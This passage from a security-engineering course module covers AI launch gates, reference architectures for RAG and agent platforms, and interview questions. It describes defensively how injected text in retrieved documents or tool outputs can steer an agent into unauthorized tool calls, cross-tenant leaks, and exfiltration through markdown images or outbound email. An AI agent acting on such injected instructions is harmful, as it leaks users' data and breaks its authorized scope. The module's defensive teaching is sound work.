| A1: read-only retrieval of user's own data | RAG over the user's docs | Tenant/user isolation in retrieval; output-rendering review (exfil via markdown) |
| A2: read tools across data sources | Agent searches email + drive | Indirect-injection evals; egress controls; data-flow review |
| A3: write/state-changing tools | Agent sends email, edits files, refunds | Policy gateway; scoped/delegated credentials; HITL for high-impact actions; kill switches; red-team gate |
| A4: code execution / broad autonomy | Coding agent, computer use | Sandboxed execution (microVM/gVisor), egress allowlist, no ambient credentials, per-session identity, full audit; dedicated red-team operation |

### 11.2 Launch artifacts

- **System card / model card.** What the system is, intended and out-of-scope uses, model(s) used, data
  sources, evaluations run (security, safety and quality) with results, known limitations, and mitigations.
  Model cards (Mitchell et al., 2019) describe models. System cards describe the deployed product, including
  tools and guardrails.
- **AI threat model.** Every source of untrusted tokens (user, retrieved docs, tool outputs, web, other agents),
  every tool and its authority, and the data-flow paths to exfiltration sinks (Modules 20–22).
- **Eval report.** Attack-success rates on prompt-injection suites (direct and indirect), tool-misuse scenarios,
  data-exfil scenarios, and cross-tenant canaries. Report confidence intervals and the suite version.
- **Red-team report.** Human red team findings, especially novel chains. Note which became regression evals.

### 11.3 Red-team gates and eval thresholds

A **gate** is a pre-agreed, measurable launch condition:

```
GATE (A3 launch, "Assist" refunds):
  - 0 successful cross-tenant retrievals on the canary suite (n = 2,000)         [hard invariant]
  - 0 successful unauthorized state-changing tool calls on the injection suite  [hard: enforced by PDP]
  - Indirect-injection attack success rate (any policy-violating output) <= 2% with 95% CI upper bound <= 3%
  - Red team: no open critical/high findings; all highs converted into regression evals
  - Kill switch for each state-changing tool tested in staging (< 60 s to take effect)
```

Notice the split: properties enforced **by deterministic controls** get *zero-tolerance* gates (they should be
impossible, so any success is a bug). Properties that depend on **model behaviour** get *rate* gates with
statistics, because you can't prove a model never misbehaves. If a property can only be met as a rate but its
violation is catastrophic, that's the signal to move it into a deterministic control.

### 11.4 Staged rollout and operations

Internal dogfood → trusted testers → small percentage → GA, with per-tool and per-tenant flags. Kill switches
must be runtime config, not deploys. Monitor tool-call deny rates, injection classifier hits, anomalous tool
sequences, cost per session (denial of wallet), and user reports. Write the incident runbook *before*
launch: "a working injection is posted on social media: who flips which switch?"

> **In production:** At AI labs, the launch review for a new model or agent capability often includes both
> security gates (weights protection, abuse of tool access) and safety gates (dangerous-capability evals,
> policy compliance). Know which gate you own and how the two interact. A safety mitigation implemented as a
> system-prompt instruction is not a security control.

---

## 12. Reference architectures

These are the designs you should be able to draw on a whiteboard in an interview and defend line by line.

### 12.1 (a) Multi-tenant SaaS

```
                    Internet
                       │
              ┌────────▼─────────┐   WAF / bot mgmt / DDoS; TLS termination; rate limits per IP & tenant
              │  Edge / CDN      │
              └────────┬─────────┘
              ┌────────▼─────────┐   authenticates user (OIDC session / API token), resolves tenant from the
              │  API gateway     │   TOKEN (never from a header/param), injects signed identity context
              └────────┬─────────┘
          ┌────────────┼──────────────────────────┐            ┌──────────────────────────────┐
   ┌──────▼─────┐ ┌────▼───────┐ ┌──────────────┐ │   authz    │ Policy engine (PDP)           │
   │ Service A  │ │ Service B  │ │ Async workers│◄┼───────────►│ RBAC/ReBAC/ABAC; tenant is a  │
   │ (paved     │ │            │ │ (jobs carry  │ │  queries   │ mandatory attribute; decision │
   │  road SDK) │ │            │ │ tenant ctx)  │ │            │ logs -> audit                 │
   └──────┬─────┘ └────┬───────┘ └──────┬───────┘ │            └──────────────────────────────┘
          │  mTLS + workload identity (SPIFFE) between all services; default-deny network policy
   ┌──────▼──────────────▼───────────────▼──────┐   ┌──────────────────┐  ┌───────────────────────────┐
   │ Data layer                                  │   │ Secrets manager  │  │ KMS: per-tenant data keys │
   │  - row-level security keyed on tenant_id    │   │ (workload ident.)│  │ (envelope encryption; BYOK│
   │    (set from identity context, per txn)     │   └──────────────────┘  │  for enterprise tier)     │
   │  - or schema/DB-per-tenant for top tier     │                         └───────────────────────────┘
   └─────────────────────────────────────────────┘
   Cross-cutting: audit log (append-only, tenant-visible export), SIEM, per-tenant rate limits & quotas,
   staff access via JIT + approval + tenant-visible access transparency, backups encrypted per tenant.
```

**Key invariants:**
1. Tenant identity comes **only** from the authenticated token and propagates as signed context. No request
   field can override it.
2. **Defense in depth on isolation:** application filter (paved-road repository layer adds `tenant_id`), *and*
   database enforcement (Postgres RLS with `SET app.tenant_id` per transaction), *and* tests (cross-tenant canary).
3. Every async path (queues, caches, search indexes, exports, logs) carries and enforces tenant context.
   **Caches and search indexes are where isolation usually breaks.**
4. Isolation tiers: pooled (shared tables + RLS), bridge (schema per tenant), silo (account/DB per tenant) for
   regulated customers.

**Failure modes to probe:** IDOR via object IDs that aren't tenant-scoped; cache keys missing tenant; background
jobs running as a superuser; search indexes shared without filters; admin tooling bypassing RLS; noisy-neighbor DoS.

### 12.2 (b) LLM application with RAG and tools

```
 User ──► App frontend ──► API (authn: user U in tenant T)
                               │
                ┌──────────────▼───────────────────────────────────────────────────────────────┐
                │ Orchestrator                                                                 │
                │  1. input checks (size, rate, injection classifier: signal, not boundary)    │
                │  2. retrieve(query, principal=U@T) ─────────────► Retrieval service          │
                │        ◄── chunks tagged {source, acl, trust=untrusted}   │ ACL filter = U's   │
                │                                                          │ permissions at     │
                │  3. prompt = system + [UNTRUSTED: chunks] + user msg     │ query time (not   │
                │  4. LLM call ───────────────────────► Model API           │ at index time only)│
                │  5. proposed tool calls ─────► Policy gateway (PDP+PEP) ─────► Tools (via      │
                │        allow / deny / needs-confirmation     │                 scoped creds    │
                │                                              │                 for U, not app) │
                │  6. output handling: render-safe (no auto-loading external images/links to     │
                │     unknown hosts), PII/secret redaction, citations                           │
                └───────────────┬───────────────────────────────────────────────────────────────┘
                                ▼
                 Audit: prompt hash, retrieved doc IDs, tool decisions, model/version, policy version
                 Evals in CI: injection suites, cross-user canaries, exfil-via-render tests
```

**Key invariants:**
1. **Retrieval enforces the caller's permissions**, evaluated at query time against the source system's ACLs
   (documents get re-shared and unshared). Indexing-time ACL snapshots go stale.
2. **Everything retrieved or returned by a tool is untrusted data.** It may contain instructions. The model may follow them.
3. **Tools run with the user's delegated, scoped authority**, never with an app-wide service account (the
   confused deputy, Module 21/22).
4. **Exfiltration sinks are controlled:** markdown images, links, tool calls with network egress, and
   outbound email. Render images only from allowlisted hosts. Egress through an allowlisting proxy.
5. **State-changing actions influenced by untrusted content** require confirmation or are denied (taint-aware policy).

### 12.3 (c) Agent platform with sandboxed execution, identity broker, policy engine and audit

```
                         ┌────────────────────────────────────────────────────────────────────┐
  Human principal ──────►│ Agent control plane                                                │
  (user U, via OIDC)     │  - task intake: U delegates task τ to agent instance A_k            │
                         │  - creates session S = {U, A_k, τ, scopes requested, expiry}        │
                         └───────┬───────────────────────────────┬────────────────────────────┘
                                 │ launch                        │ register S
                  ┌──────────────▼─────────────┐    ┌────────────▼──────────────────────────────┐
                  │ Sandbox (per session)      │    │ Identity broker                            │
                  │ microVM (Firecracker) or   │    │  - mints agent identity: SPIFFE ID /       │
                  │ gVisor; non-root; RO rootfs│    │    workload token for A_k bound to S        │
                  │ no ambient creds; no IMDS  │    │  - token exchange (RFC 8693): {U delegates │
                  │ egress ONLY via proxy      │    │    to A_k, scope ⊆ U's, aud=tool, ttl=5m}  │
                  │ ┌───────────────────────┐  │    │  - holds upstream OAuth refresh tokens;    │
                  │ │ agent runtime (LLM    │  │    │    agent NEVER sees long-lived secrets     │
                  │ │ loop) + code exec     │  │    │  - step-up: asks U for consent on new scope│
                  │ └──────────┬────────────┘  │    └────────────▲──────────────────────────────┘
                  └────────────┼───────────────┘                 │ get token (if PDP allows)
                               │ every tool call / egress request │
                  ┌────────────▼─────────────────────────────────┴─────────────────────────────┐
                  │ Tool gateway (PEP) ── query ──► Policy engine (PDP: Cedar/OPA/Rego)         │
                  │  input: principal chain (U → A_k), session S, tool, args, resource,          │
                  │         data-flow labels (taint from untrusted sources), budget/rate state    │
                  │  output: allow | deny | require_approval(U) | allow_with_obligations          │
                  │          (e.g. redact, log-full, limit-recipients)                            │
                  └───────┬───────────────────────────┬───────────────────────────┬─────────────┘
                          ▼                           ▼                           ▼
                    MCP servers / internal APIs   Egress proxy (allowlist,   Approval service
                    (verify token aud/scope,      DLP tripwires)             (push to U; signed
                     enforce object-level authz)                             decision -> PDP)
     ┌──────────────────────────────────────────────────────────────────────────────────────────────┐
     │ Audit (append-only, separate account): who (U), which agent (A_k, model+version), session S,   │
     │ tool, args hash, PDP decision + policy version, token jti, approvals, sandbox events, egress   │
     │ -> SIEM detections: tool-sequence anomalies, deny bursts, new egress domains, budget spikes   │
     └──────────────────────────────────────────────────────────────────────────────────────────────┘
```

**Key design decisions and why:**

| Decision | Why |
|---|---|
| Per-session microVM/gVisor sandbox, no ambient credentials | Code execution is a given for agents. Assume the runtime is attacker-controlled (via injection) and contain it. Container isolation alone shares the host kernel (Module 14). |
| Identity broker holds the real credentials | The agent gets only short-lived, audience-bound, down-scoped tokens per call. A stolen token is worth minutes and one tool. |
| Token exchange with **delegation chain** (`act` claim) | Downstream services see both U and A_k, so authz and audit can distinguish "U did it" from "agent A acting for U did it". |
| Policy engine outside the model | Decisions are deterministic, testable, versioned and explainable. The model can *propose*, but it can't *authorize*. |
| Taint / data-flow labels in policy input | Stops "read secret → send email" chains that are individually allowed (Module 21). |
| `require_approval` as a first-class outcome | Human-in-the-loop for high-impact actions, with the approval itself signed and audited. Avoid approval fatigue by reserving it for genuinely high impact. |
| Egress proxy | Most exfiltration needs network egress. An allowlist turns "any URL" into "these 12 domains". |
| Append-only audit in a separate account | Agents and operators can't erase their trail. Detections run on it. |

**Failure modes to probe:** tokens with broader scope than the task needs; agents that can call the broker to
mint new scopes without user consent; tool servers that don't verify `aud`, so tokens get replayed across tools;
sandboxes with access to the metadata service or the Docker socket; approval prompts that don't show the
exact action (the user approves "send email" without seeing the recipient); policy that ignores multi-step
data flows; multi-agent setups where agent B trusts agent A's output as instructions (Module 21/22).

> **Interview tip:** When drawing (c), say the invariant out loud: *"No security property of this platform
> depends on the model behaving. I assume the agent runtime is fully attacker-controlled after the first
> untrusted token, and ask what it can still do."* That framing is what interviewers at AI labs look for.

---

## Defense-in-depth summary

| Control | Layer | Stops what | Does NOT stop what |
|---|---|---|---|
| Typed query builder / ORM | Code (paved road) | SQLi via values | Identifier injection if identifiers come from input; raw-SQL escape hatches |
| Auto-escaping templates + Trusted Types | Code / browser | Reflected/stored XSS in HTML contexts | Unsafe sinks via escape hatches; DOM XSS in hand-written JS; non-HTML contexts |
| Deny-by-default router + central policy | Code / platform | Forgotten authz checks (IDOR), inconsistent rules | Wrong policy logic; authz on async paths that bypass the router |
| Guardrail lint / policy-as-code in CI | SDLC | Drift off the paved road | Code that isn't scanned; suppressions |
| Tiered design review | Process | Architectural flaws before code | Implementation bugs; reviews that happen too late |
| Threat-model templates & libraries | Process | Repeated design mistakes across teams | Novel architectures (need a full model) |
| CVSS+EPSS+KEV+reachability prioritization | Vuln mgmt | Wasting effort on unexploitable noise; missing exploited bugs | Zero-days; bad asset inventory |
| Bug bounty | External testing | Bugs that slipped past everything else | Classes of bugs researchers can't see (internal, logic needing insider context) |
| Risk acceptance with expiry | Governance | Silent, permanent risk | A business that accepts everything |
| AI launch gates (evals + red team) | Process / AI | Shipping known-exploitable agent behaviours | Novel attacks after launch (need monitoring + kill switches) |
| Policy gateway + scoped delegated creds | Runtime / AI | Injection → unauthorized tool action; confused deputy | Allowed-but-harmful actions; wrong answers within policy |
| Sandboxed execution + egress proxy | Runtime / infra | Agent code exec → host/cloud compromise; exfil to arbitrary hosts | Exfil to allowlisted hosts; side channels |
| Append-only audit + detections | D&R | Undetected abuse; evidence tampering | Prevention (it's after the fact) |

## Common mistakes engineers make

1. **Fixing the instance, not the class.** Patching one XSS without asking why the framework allowed it.
2. **Shipping a paved road without adoption work.** No docs, no codemods, no metrics, so nobody uses it.
3. **Using the prompt as a security control.** "The system prompt says only use tenant X's docs." Every
   such sentence in a design doc is a finding.
4. **App-wide service accounts behind user-facing features.** The confused deputy is the most common critical
   flaw in LLM-app designs.
5. **Reviewing designs at launch time.** By then the architecture is fixed and the review is a negotiation.
6. **CVSS-only prioritization.** Huge backlogs, ignored SLAs, and the exploited bug lost in the noise.
7. **Vanity metrics.** Reporting activity counts that no decision depends on.
8. **Risk acceptance without expiry** or accepted by the wrong person (security can't accept business risk).
9. **Treating logs as an audit trail** when the logged component can rewrite them, or when they lack the principal.
10. **Equating "behind the VPN/VPC" with "authenticated".** Internal traffic needs identity too.
11. **Rate gates for properties that need invariants.** "Cross-tenant leak rate below 1%" is not a launch
    gate. It's a bug with a rate.
12. **Kill switches that require a deploy.** In an incident, minutes matter.

## Labs

| Lab | What you do | Difficulty | Time |
|---|---|---|---|
| [26.A Paved road](labs/paved-road/LAB.md) | Exploit SQLi, XSS and IDOR in a raw-SQL/string-template app; build a typed query builder, auto-escaping templates and a deny-by-default authz router; add an AST guardrail. `test.sh` proves all three exploits work before and fail after. | Intermediate | 3–4 h |
| [26.B Design review](labs/design-review/LAB.md) | Review a realistic AI-agent SaaS design with 19 planted flaws; write findings JSON; self-check with `reference/check_findings.py`. | Advanced | 3–5 h |

Run both: `make test-labs M=26`.

**Project:** [project.md](project.md): build a "security platform in a box" for a fictional company.

## Interview questions

<details><summary>1. What's a paved road, and how do you get engineers to adopt it?</summary>

A paved road is a supported, secure-by-default way to build something (a framework, library, service
template or platform) that makes the secure path the easiest one, so whole bug classes disappear without
per-engineer effort. Adoption: build it with a pilot team; make it *better* than the alternative
(performance, docs, features); automate migration with codemods; measure adoption per team; then add
guardrails progressively: lint warnings, blocking for new code, and finally for all code, with an exception
process. Track escape-hatch usage. Don't mandate before it's good.
</details>

<details><summary>2. Walk me through how you'd run a design review for a new feature.</summary>

Intake and risk-tier it (auth? multi-tenant data? new parsers? LLM with tools?). Read the doc and restate
the system. Draw a DFD with trust boundaries. Identify assets and principals. Walk the lenses: tenancy,
identity/authz per operation (where is each check *enforced*?), untrusted input → sinks, secrets, exposure
and egress, data lifecycle and third parties, operability (audit, kill switches, rollout). Write findings
with severity, impact, attack, specific fix and launch-blocker status. Agree on launch conditions, file
tickets with owners, record accepted risks with expiry, and verify before launch.
</details>

<details><summary>3. CVSS vs EPSS vs KEV: how do you use them together?</summary>

CVSS measures severity if exploited (generic impact). EPSS estimates the probability of exploitation in the
next 30 days. KEV confirms exploitation in the wild. Use KEV as an override (fix now, especially if exposed),
then combine CVSS with EPSS/exploit availability, exposure (internet-facing?), reachability (is the vulnerable
function called?) and asset criticality. A CVSS 9.8 in an unreachable dev dependency can wait. A CVSS 7.5 on
KEV in your edge proxy can't.
</details>

<details><summary>4. How would you design SLAs for vulnerability remediation?</summary>

Define priorities from severity × likelihood × exposure (not CVSS alone). Set SLAs per priority (e.g. P0
24–72 h with mitigation in 24 h, P1 7 days, P2 30, P3 90). Measure median and p90 time-to-remediate and
SLA adherence per team. Handle exceptions with risk acceptance that expires. Invest in base-image and
dependency automation so most fixes are automatic. Make sure every asset has an owner first: SLAs without
ownership are fiction.
</details>

<details><summary>5. What metrics would you report to the board about AppSec?</summary>

Outcome metrics with denominators and trends: paved-road adoption (% internet-facing services), coverage of
key controls on crown-jewel assets, time-to-remediate for P0/P1 and KEV exposure window, recurrence rates of
top bug classes, % tier-2/3 launches reviewed before launch, and the open risk register (accepted risks by
severity and age). One slide on top risks and what we're doing about them. Avoid activity counts.
</details>

<details><summary>6. Where does security end and Trust & Safety begin for an LLM product?</summary>

Security covers attackers making the system act outside its intended authority: cross-user/tenant data
access, injection-driven tool misuse, exfiltration, weights theft, infrastructure compromise. T&S/safety
covers legitimate users getting disallowed content or uses within their own authority (jailbreaks for harmful
content, spam, fraud). Overlaps (abuse at scale, account takeover) need explicit ownership. Write the boundary
into bounty scope and incident routing.
</details>

<details><summary>7. A team says "the system prompt tells the model to only use the current tenant's documents". Response?</summary>

That's a request to a probabilistic component, not a control. Attackers can raise the failure rate on purpose,
and any failure is a cross-tenant breach. Enforce tenant scoping in the retrieval query from the authenticated
session (metadata filter or per-tenant index), assert on results, and add a cross-tenant canary test to CI.
Keep the prompt instruction only as a quality hint.
</details>

<details><summary>8. How do you scale threat modeling to hundreds of services?</summary>

Tier by risk. Write threat models for common architecture *patterns* once (with paved-road mitigations
pre-filled) so teams model only the delta. Keep a threat library mapping threats to standard mitigations.
Store models as code next to the service and re-trigger review in CI when boundary-crossing flows change.
Train champions to do tier-1. Mine the models for patterns that justify new paved roads.
</details>

<details><summary>9. Design a bug bounty program for a company launching an AI agent product.</summary>

Start with a VDP and security.txt, then a private bounty, then public. Scope: product domains, APIs and the
agent. In scope: injection leading to unauthorized actions or data access, cross-tenant issues, tool abuse,
exfiltration, authz bugs. Out of scope (route to the safety channel): jailbreaks for content, hallucinations.
Rules: test accounts only, no DoS, no social engineering, PoC-minimum data access. Safe-harbor language.
Rewards by severity × asset. SLAs for response, triage and payment. Internal: triage capacity, a fix SLA, and
a feedback loop from each report to variant analysis, a regression eval and a paved-road fix.
</details>

<details><summary>10. What's a red-team gate for an AI launch? Give an example.</summary>

A pre-agreed, measurable go/no-go criterion. Deterministic properties get zero-tolerance gates (0 cross-tenant
retrievals on n=2,000 canaries; 0 unauthorized state-changing tool calls on the injection suite, because the
policy engine should make them impossible). Model-behaviour properties get statistical gates (indirect
injection success ≤ 2% with a CI upper bound ≤ 3% on a held-out, versioned suite). Plus: no open critical/high
red-team findings, findings converted to regression evals, kill switches tested.
</details>

<details><summary>11. Draw a reference architecture for an agent platform that runs code.</summary>

See §12.3: a per-session microVM sandbox with no ambient credentials and egress only via an allowlisting proxy;
an identity broker doing token exchange to mint short-lived, audience-bound, down-scoped tokens carrying the
delegation chain (user → agent); a tool gateway (PEP) consulting a policy engine (PDP) with principal, session,
tool, args, resource and taint labels, returning allow/deny/require-approval/obligations; tools verifying
token audience and object-level authz; an approval service; and an append-only audit store feeding detections.
State the invariant: assume the runtime is attacker-controlled.
</details>

<details><summary>12. How do you enforce tenant isolation in a pooled multi-tenant database?</summary>

Tenant from the authenticated token only. The repository layer adds `tenant_id` predicates automatically (a
paved road). The database enforces row-level security with the tenant set per transaction from the identity
context, using a plain role that is neither a superuser nor the table owner (superusers and `BYPASSRLS`
roles always skip RLS; owners skip it unless the table uses `FORCE ROW LEVEL SECURITY`). Composite keys or tenant-scoped IDs. Every async path, cache key and search index carries the
tenant. Cross-tenant canary tests in CI. Silo the top tier if contracts require it.
</details>

<details><summary>13. What's wrong with "security reviewed it at launch"?</summary>

Too late: the architecture is fixed, findings turn into negotiations or accepted risks, and the cost of
change peaks. Engage at the design stage through tiered intake triggered by planning tools. Launch review
should verify conditions agreed earlier, not discover them.
</details>

<details><summary>14. When is risk acceptance the right call, and how do you run it?</summary>

When fixing costs more than the risk warrants right now, or a fix is scheduled but not immediate. The
business owner accepts (at a level scaled to severity), with documented compensating controls, residual
risk, an expiry date and a tracking ticket. Security advises and records. Report the register to leadership.
Acceptances expire and need re-approval at a higher level.
</details>

<details><summary>15. How would you build a security champions program that doesn't fizzle?</summary>

Volunteers with explicit manager-approved time allocation; recognition in performance reviews; a curriculum
and regular sessions; real responsibilities (tier-1 reviews, finding triage) with a security partner to
escalate to; a community channel; and metrics (pre-merge catches, tier-1 throughput, retention). Champions
programs die when the work is unrecognized extra work.
</details>

<details><summary>16. Your paved-road authz library returns 404 instead of 403 on denial. Why?</summary>

So attackers can't distinguish "exists but forbidden" from "doesn't exist", which prevents ID enumeration
and existence oracles. The trade-off: debugging is harder, so log the real reason server-side with a
request ID. Some APIs legitimately return 403 when the resource's existence isn't sensitive.
</details>

<details><summary>17. What's the single most common critical flaw in LLM-with-tools designs, and the fix?</summary>

The confused deputy: tools run with an application-wide, highly privileged identity, and the user (or anyone
whose text reaches the context) steers which calls happen. Fix: per-session delegated, down-scoped, short-lived
credentials for the actual principal; object-level authz in the downstream services; a policy gateway for
tool calls; and HITL for high-impact actions.
</details>

## Further reading

- Google, *Building Secure and Reliable Systems* (O'Reilly, 2020), free online. Chapters on design for least
  privilege, safe libraries and code review at scale.
- Christoph Kern, "Securing the Tangled Web" (CACM 2014) and Google's "Safe coding" / "Secure by Design at
  Google" papers on eliminating XSS and SQLi with safe APIs.
- Netflix Tech Blog, "The Paved Road" posts and "Scaling Appsec at Netflix".
- CISA, *Secure by Design* principles and pledge (2023–2024).
- FIRST: CVSS v3.1 and v4.0 specifications; EPSS documentation and model papers (Jacobs et al.).
- CISA Known Exploited Vulnerabilities Catalog; CISA/CMU SEI SSVC guide.
- OWASP SAMM; BSIMM reports (descriptive data on real security programs).
- RFC 9116 (security.txt); disclose.io safe-harbor templates; ISO/IEC 29147 and 30111.
- Mitchell et al., "Model Cards for Model Reporting" (2019); published system cards from major AI labs.
- NIST AI RMF 1.0 and the Generative AI Profile (NIST AI 600-1); OWASP Top 10 for LLM Applications; OWASP
  Agentic AI threats and mitigations; MITRE ATLAS.
- Zanzibar: Google's Consistent, Global Authorization System (USENIX ATC 2019); AWS Cedar docs; Open Policy Agent docs.
- RFC 8693 (OAuth 2.0 Token Exchange); SPIFFE/SPIRE docs; Firecracker and gVisor design docs.
- Adam Shostack, *Threat Modeling: Designing for Security* (Wiley, 2014); the Threat Modeling Manifesto.

## Ethics & legal note

The design review in this module is fictional, and the labs bind to `127.0.0.1`. Architecture work makes you
privy to how real systems fail. Treat design docs, findings and risk registers as confidential, share them
on a need-to-know basis, and never test a production system (even your employer's) without explicit
authorization and rules of engagement. Bug bounty work is only legal within the program's published scope and rules.
